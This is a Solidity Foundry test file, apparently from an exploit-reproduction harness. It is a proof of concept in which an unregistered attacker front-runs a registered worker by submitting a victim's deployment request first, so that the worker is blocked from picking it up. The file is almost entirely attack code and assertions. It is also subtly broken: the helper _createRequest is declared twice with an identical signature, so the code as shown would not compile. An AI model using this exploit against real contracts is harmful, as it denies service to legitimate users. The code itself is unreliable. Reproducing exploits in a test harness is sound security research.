// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xBEEF);
    address internal constant VICTIM = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);

        // Legitimate worker registers a public key.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Before probe: victim creates request A, registered worker picks it up.
        bytes32 reqA = _createRequest(bytes32(uint256(1)));
        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, bytes32(uint256(1)), reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "worker could not pick up before attack");

        // Attack: victim creates request B, unregistered attacker front-runs worker.
        bytes32 reqB = _createRequest(bytes32(uint256(2)));
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), reqB);

        // After probe: registered worker cannot pick up fresh request B.
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, bytes32(uint256(2)), reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "registered worker should be blocked by unregistered attacker");
    }

    function _createRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }
}
